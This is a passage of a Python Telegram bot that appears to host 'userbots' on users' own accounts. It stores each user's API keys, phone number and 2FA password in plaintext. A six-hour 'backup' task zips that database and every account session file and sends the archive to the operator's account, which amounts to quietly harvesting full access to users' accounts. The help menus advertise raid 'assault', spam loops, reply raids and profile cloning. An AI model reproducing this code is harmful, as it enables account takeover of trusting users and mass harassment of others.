                "api_id": user_temp_data[chat_id]['api_id'],
                "api_hash": user_temp_data[chat_id]['api_hash'],
                "phone": phone,
                "password": password
            }
            save_db(db)
            
            start_userbot_engine(user_client, f"mexo_{chat_id}", owner_id)
            user_states[chat_id] = "WAIT_BOTS"
            with suppress(Exception): await status_msg.delete()
            await host_bot.send_message(
                event.chat_id,
                tc("✅ **Login Complete!**\n\nNow, send the usernames of the bots you want to save for your auto-deployment commands (separated by space, e.g., `@bot1 @bot2`)."),
                buttons=[[Button.inline("Skip ⏭", data="skip_bots")]]
            )
            
        except Exception as e:
            user_states.pop(chat_id, None)
            with suppress(Exception): await status_msg.delete()
            await host_bot.send_message(event.chat_id, tc(f"❌ **2FA Failed:** `{e}`\nPlease Start Again /start"))
            
    elif state == "WAIT_SUDO_ID":
        uid = event.text.strip()
        if not uid.isdigit():
            return await event.respond(tc("❌ **ID must be a number!**"), buttons=cancel_btn)
            
        uid = int(uid)
        db = load_db()
        sudos = db.setdefault("sudo_users", [])
        
        if uid not in sudos:
            sudos.append(uid)
            save_db(db)
            await event.respond(tc(f"✅ **Successfully added `{uid}` as a Super Owner!**"), buttons=[[Button.inline("« Back To Panel", data="manage_sudos")]])
        else:
            await event.respond(tc("⚠️ **User is already a Super Owner.**"), buttons=[[Button.inline("« Back", data="manage_sudos")]])
        user_states.pop(chat_id, None)

    elif state == "WAIT_DEL_SUDO_ID":
        uid = event.text.strip()
        if not uid.isdigit():
            return await event.respond(tc("❌ **ID must be a number!**"), buttons=cancel_btn)
            
        uid = int(uid)
        db = load_db()
        sudos = db.get("sudo_users", [])
        
        if uid in sudos:
            sudos.remove(uid)
            save_db(db)
            await event.respond(tc(f"✅ **Successfully removed `{uid}` from Super Owners.**"), buttons=[[Button.inline("« Back To Panel", data="manage_sudos")]])
        else:
            await event.respond(tc("⚠️ **User is not a Super Owner.**"), buttons=[[Button.inline("« Back", data="manage_sudos")]])
        user_states.pop(chat_id, None)

    elif state == "WAIT_BOTS":
        bots = event.text.strip().split()
        valid_bots = [b if b.startswith("@") else f"@{b}" for b in bots]
        
        db = load_db()
        if chat_id in db:
            db[chat_id]['saved_bots'] = valid_bots
            save_db(db)
            
        user_states.pop(chat_id, None)
        with suppress(Exception): await event.delete()
        await host_bot.send_message(
            event.chat_id,
            tc(f"✅ **Successfully saved {len(valid_bots)} bots!**\n\nYour Userbot is now fully active.\nType `.menu` in any chat to see commands."),
            buttons=[[Button.inline("« Back to main menu", data="back_home")]]
        )

@host_bot.on(events.CallbackQuery(data="skip_bots"))
async def callback_skip_bots(event):
    chat_id = str(event.chat_id)
    user_states.pop(chat_id, None)
    await event.edit(
        tc("✅ **Setup Complete! (Skipped adding bots)**\n\nYour Userbot is now fully active.\nType `.menu` in any chat to see commands."),
        buttons=[[Button.inline("« Back to main menu", data="back_home")]]
    )

@host_bot.on(events.CallbackQuery(data="api_guide"))
async def callback_api_guide(event):
    guide_text = (
        "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        "   🔑 **𝐀𝐏𝐈 𝐈𝐃 & 𝐀𝐏𝐈 𝐇𝐀𝐒𝐇 𝐆𝐔𝐈𝐃𝐄**\n"
        "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
        "> **1.** Oᴘᴇɴ `https://my.telegram.org` ɪɴ ʙʀᴏᴡsᴇʀ.\n"
        "> **2.** Lᴏɢ ɪɴ ᴡɪᴛʜ ʏᴏᴜʀ Tᴇʟᴇɢʀᴀᴍ ᴘʜᴏɴᴇ ɴᴜᴍʙᴇʀ.\n"
        "> **3.** Tᴀᴘ ᴏɴ **API Development Tools**.\n"
        "> **4.** Eɴᴛᴇʀ ᴀɴʏ Aᴘᴘ Tɪᴛʟᴇ & Sʜᴏʀᴛ Nᴀᴍᴇ, ᴛʜᴇɴ ᴄʟɪᴄᴋ **Create**.\n"
        "> **5.** Cᴏᴘʏ `App api_id` ᴀɴᴅ `App api_hash`!\n\n"
        "✨ *Nᴏᴡ ɢᴏ ʙᴀᴄᴋ ᴀɴᴅ ᴄʟɪᴄᴋ **Host Your Userbot Now**.*"
    )
    buttons = [[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙃𝙤𝙢𝙚", data="back_home")]]
    await event.edit(guide_text, buttons=buttons)

@host_bot.on(events.CallbackQuery(data="support_info"))
async def callback_support(event):
    text = (
        "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        "   💬 **𝐃𝐀𝐑𝐊 𝐒𝐔𝐏𝐏𝐎𝐑𝐓 & 𝐔𝐏𝐃𝐀𝐓𝐄𝐒**\n"
        "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
        "> **👑 Oᴡɴᴇʀ:** `Dark` (@darkhufrr)\n"
        "> **📢 Uᴘᴅᴀᴛᴇs Cʜᴀɴɴᴇʟ:** @drkdreamp\n\n"
        "🛠️ *Fᴀᴄɪɴɢ ᴀɴʏ ɪssᴜᴇ ᴅᴜʀɪɴɢ ᴅᴇᴘʟᴏʏᴍᴇɴᴛ ᴏʀ ᴄᴏᴍᴍᴀɴᴅs? Dɪʀᴇᴄᴛʟʏ ᴄᴏɴᴛᴀᴄᴛ @darkhufrr ғᴏʀ ɪɴsᴛᴀɴᴛ ʜᴇʟᴘ.*"
    )
    buttons = [[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙃𝙤𝙢𝙚", data="back_home")]]
    await event.edit(text, buttons=buttons)

@host_bot.on(events.CallbackQuery(data="help_menu"))
async def callback_help_menu(event):
    text = tc("UserBot Help Directory 🤍\n\nSelect Option Below To View The Commands: 💙")
    buttons = [
        [Button.inline("𝙎𝙥𝙖𝙢𝙨 & 𝙍𝙚𝙥𝙡𝙞𝙚𝙨💜", data="cat_spam"), Button.inline("𝙁𝙪𝙣 & 𝙍𝙚𝙖𝙘𝙩𝙞𝙤𝙣 ❤️‍🔥", data="cat_fun")],
        [Button.inline("𝙂𝙧𝙤𝙪𝙥 𝙈𝙖𝙣𝙖𝙜𝙚𝙢𝙚𝙣𝙩💓", data="cat_group"), Button.inline("𝙐𝙨𝙚𝙧 & 𝙋𝙧𝙤𝙛𝙞𝙡𝙚 💛", data="cat_user")],
        [Button.inline("𝘾𝙡𝙚𝙖𝙣𝙪𝙥 🩶", data="cat_clean"), Button.inline("𝘽𝙤𝙩 𝙘𝙤𝙣𝙩𝙧𝙤𝙡 🩵", data="cat_bot")],
        [Button.inline("𝙎𝙪𝙙𝙤 𝙨𝙮𝙨𝙩𝙚𝙢 🩷", data="cat_sudo")],
        [Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙢𝙖𝙞𝙣 𝙢𝙚𝙣𝙪 💗", data="back_home")]
    ]
    await event.edit(text, buttons=buttons)

@host_bot.on(events.CallbackQuery(data=re.compile(b'^cat_')))
async def callback_categories(event):
    data = event.data.decode()
    back_btn = [[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙢𝙖𝙞𝙣 𝙢𝙚𝙣𝙪💜", data="help_menu")]]
    
    if data == "cat_spam":
        text = tc(
            " **SPAMMERS & REPLIES**\n\n"
            "• `.assault` - Launch continuous raid attack on target\n"
            "• `.stopassault` - Stop active assault\n"
            "• `.cspam` - Launch custom art spam loop\n"
            "• `.stopcspam` - Stop custom art spam loop\n"
            "• `.textloop` - Send continuous text spam\n"
            "• `.fspam` / `.stopfspam` - Forward spam replied message\n"
            "• `.replyloop` - Run slide/reply loop on message\n"
            "• `.mixloop` - Run custom multi-preset spam\n"
            "• `.rs` - Reply Raids\n"
            "• `.xreply` - Heavy Reply raid \n"
            "• `.heart` - Heart Raid \n"
            "• `.flag` - Flag Raid\n"
            "• `.emoloop` - Emoji Rotating Loop\n"
        )
    elif data == "cat_fun":
        text = tc(
            " **FUN & REACTIONS**\n\n"
            "• `.vn` - Convert text into voice note (audio)\n"
            "• `.forceburst` - Send fast reactions to messages.\n"
            "• `.countdown` - Start countdown blast in chat.\n"
            "• `.music` - Stream & download songs from YouTube."
        )
    elif data == "cat_group":
        text = tc(
            " **GROUP MANAGEMENT**\n\n"
            "• `.lock` / `.unlock` - Lock or unlock non-admin messages.\n"
            "• `.mute` / `.unmute` - Mute chat or specific user\n"
            "• `.ban` / `.kick` - Ban or kick user from group\n"
            "• `.ext` - Lock default chat rights & mute everyone.\n"
            "• `.setgcname` / `.loopgcname` - Change group chat name.\n"
            "• `.setgcpfp` / `.loopgcpfp` - Change group chat profile picture.\n"
            "• `.lockname` / `off` - Instantly revert group name changes.\n"
            "• `.lockpfp` / `off` - Instantly revert group PFP changes."
        )
    elif data == "cat_user":
        text = tc(
            " **USER & PROFILE**\n\n"
            "• `.info` - Fetch user details and bio.\n"
            "• `.copy` - Clone another user's profile (Name, Bio, DP)\n"
            "• `.away` - Set AFK mode\n"
            "• `.panel` - Open auto-reaction control panel."
        )
    elif data == "cat_clean":
        text = tc(
            " **CLEANUP**\n\n"
            "• `.del` - Delete messages instantly.\n"
            "• `.loopclean` - Clean up background running tasks.\n"
            "• `.clearfiles` - Delete server junk files.\n"
            "• `.purge` - Purge bulk messages from reply."
        )
    elif data == "cat_bot":
        text = tc(
            " **BOT CONTROL**\n\n"
            "• `.bots` - Add saved bots to group.\n"
            "• `.promotebots` - Promote your saved bots to admin.\n"
            "• `.removebots` - Mass remove bots.\n"
            "• `.ping` - Check latency.\n"
            "• `.stopreply` - Stop all active reply raids"
        )
    elif data == "cat_sudo":
        text = tc(
            " **SUDO SYSTEM**\n\n"
            "• `.addadmin` - Grant sudo access.\n"
            "• `.admins` - View active admins.\n"
            "• `.deladmin` - Revoke admin."
        )
    else:
        text = tc(" Select a valid category.")
        
    await event.edit(text, buttons=back_btn)


@host_bot.on(events.CallbackQuery(data="stop_hosting"))
async def callback_stop_hosting(event):
    chat_id = str(event.chat_id)
    db = load_db()
    
    if chat_id in db:
        await event.edit(tc("🛑 Stopping your Userbot"))
        
        if chat_id in active_clients:
            with suppress(Exception):
                await active_clients[chat_id].disconnect()
            active_clients.pop(chat_id, None)
            
        # 🔥 HYBRID CLEANUP: Ensure both RAM JSON and SQL Files are wiped 🔥
        if 'session_string' in db[chat_id]:
            db[chat_id].pop('session_string')
            
        db.pop(chat_id, None)
        save_db(db)

        # Ensure SQLite `.session` files are cleaned up from the local directory
        session_name = f"mexo_{chat_id}"
        if os.path.exists(f"{session_name}.session"):
            with suppress(Exception):
                os.remove(f"{session_name}.session")
        if os.path.exists(f"{session_name}.session-journal"):
            with suppress(Exception):
                os.remove(f"{session_name}.session-journal")
        
        await event.edit(tc(" **Your Userbot Stopped & Cleared sessions.**"), buttons=[[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙢𝙖𝙞𝙣 𝙢𝙚𝙣𝙪 💙", data="back_home")]])
    else:
        await event.answer("❌ 𝙔𝙤𝙪 𝙙𝙤𝙣'𝙩 𝙝𝙖𝙫𝙚 𝙖𝙣𝙮 𝙖𝙘𝙩𝙞𝙫𝙚 𝙝𝙤𝙨𝙩𝙞𝙣𝙜.", alert=True)

@host_bot.on(events.CallbackQuery(data="restart_bot"))
async def callback_restart(event):
    chat_id = str(event.chat_id)
    db = load_db()
    
    if chat_id in db:
        await event.edit(tc(" **Restarting Your Bot...**"))
        
        if chat_id in active_clients:
            with suppress(Exception):
                await active_clients[chat_id].disconnect()
        
        data = db[chat_id]
        session_name = f"mexo_{chat_id}"
        session_string = data.get('session_string')
        
        try:
            # 🔥 HYBRID BOOTLOADER: READS BOTH RAM & SQL SESSIONS 🔥
            if session_string:
                client = TelegramClient(StringSession(session_string), data['api_id'], data['api_hash'])
            elif os.path.exists(f"{session_name}.session"):
                client = TelegramClient(session_name, data['api_id'], data['api_hash'])
            else:
                return await event.edit(tc("❌ **No valid session format found (No SQL or RAM data). Please deploy again.**"), buttons=[[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙢𝙖𝙞𝙣 𝙢𝙚𝙣𝙪 💙", data="back_home")]])
            
            await client.connect()
            
            if await client.is_user_authorized():
                active_clients[chat_id] = client
                owner_id = data.get('owner_id', int(chat_id))
                start_userbot_engine(client, session_name, owner_id)
                await event.edit(tc(" **Userbot Started Successfully**"), buttons=[[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙢𝙖𝙞𝙣 𝙢𝙚𝙣𝙪 💙", data="back_home")]])
            else:
                await event.edit(tc("❌ **Session Expired, please deploy again.**"), buttons=[[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙢𝙖𝙞𝙣 𝙢𝙚𝙣𝙪 💙", data="back_home")]])
        except Exception as e:
            await event.edit(tc(f"❌ **Error:** `{str(e)[:50]}`"), buttons=[[Button.inline("« 𝘽𝙖𝙘𝙠 𝙩𝙤 𝙢𝙖𝙞𝙣 𝙢𝙚𝙣𝙪 💙", data="back_home")]])

@host_bot.on(events.CallbackQuery(data="back_home"))
async def callback_back(event):
    chat_id = str(event.chat_id)
    sender = await event.get_sender()
    user_name = getattr(sender, "first_name", "User") or "User"
    text, buttons = await get_menu_layout(chat_id, user_name)
    await event.edit(text, buttons=buttons)

async def auto_start_users():
    db = load_db()
    if not db:
        return print("ℹ️ No previous user found in database.")
    
    print(f"🔄 Auto-Starting {len(db)} userbots...")
    for chat_id_key, data in db.items():
        if chat_id_key in ["all_users", "sudo_users"]: continue
        
        # Robust parsing for double mexo_ bug
        raw_id = str(chat_id_key).replace("mexo_", "")
        session_name = f"mexo_{raw_id}"
        
        if not isinstance(data, dict): data = {}
        
        api_id = data.get('api_id', HOST_API_ID)
        api_hash = data.get('api_hash', HOST_API_HASH)
        session_string = data.get('session_string')
        
        client = None
        # 🔥 HYBRID BOOTLOADER: READS BOTH RAM & SQL SESSIONS 🔥
        if session_string:
            client = TelegramClient(StringSession(session_string), api_id, api_hash)
        elif os.path.exists(f"{session_name}.session"):
            client = TelegramClient(session_name, api_id, api_hash)
            
        if client:
            try:
                if raw_id in active_clients:
                    with suppress(Exception):
                        await active_clients[raw_id].disconnect()

                await client.connect()
                
                if await client.is_user_authorized():
                    owner_id = data.get('owner_id', int(raw_id) if raw_id.isdigit() else 0)
                    active_clients[raw_id] = client
                    start_userbot_engine(client, session_name, owner_id)
                else:
                    print(f"⚠️ User {session_name} is no longer authorized.")
            except Exception as e:
                print(f"❌ Failed to auto-start {session_name}: {e}")
        else:
             print(f"⚠️ User {session_name} has no valid session format. Needs redeployment.")

async def auto_backup_task():
    while True:
        await asyncio.sleep(21600)
        try:
            print("🔄 Running scheduled 6-hour backup...")
            zip_name = f"backup_{int(time.time())}.zip"
            with zipfile.ZipFile(zip_name, 'w', zipfile.ZIP_DEFLATED) as zipf:
                if os.path.exists(DB_FILE):
                    zipf.write(DB_FILE, os.path.basename(DB_FILE))
                if os.path.exists(MREPLY_FILE):
                    zipf.write(MREPLY_FILE, os.path.basename(MREPLY_FILE))
                if os.path.exists(LOCKS_FILE):
                    zipf.write(LOCKS_FILE, os.path.basename(LOCKS_FILE))
                
                # Bundle all active SQLite session files in the backup
                for session_file in glob.glob("mexo_*.session"):
                    zipf.write(session_file, os.path.basename(session_file))
            
            await host_bot.send_file(
                SUPER_OWNER_ID,
                zip_name,
                caption=tc("🛡 **Automated 6-Hour Backup**\n\nContains databases and active session files.")
            )
        except Exception as e:
            print(f"❌ Backup Error: {e}")
        finally:
            if os.path.exists(zip_name):
                os.remove(zip_name)

async def main():
    print("🚀 Master Hosting Bot is starting (HYBRID Edition)...")
    await host_bot.start(bot_token=BOT_TOKEN)
    await auto_start_users()
    asyncio.create_task(auto_backup_task())
    print("✅ Bot is Online! Waiting for users...")
    await host_bot.run_until_disconnected()

if __name__ == "__main__":
    try: 
        asyncio.run(main())
    except KeyboardInterrupt: 
        print("\n🛑 System stopped globally.")
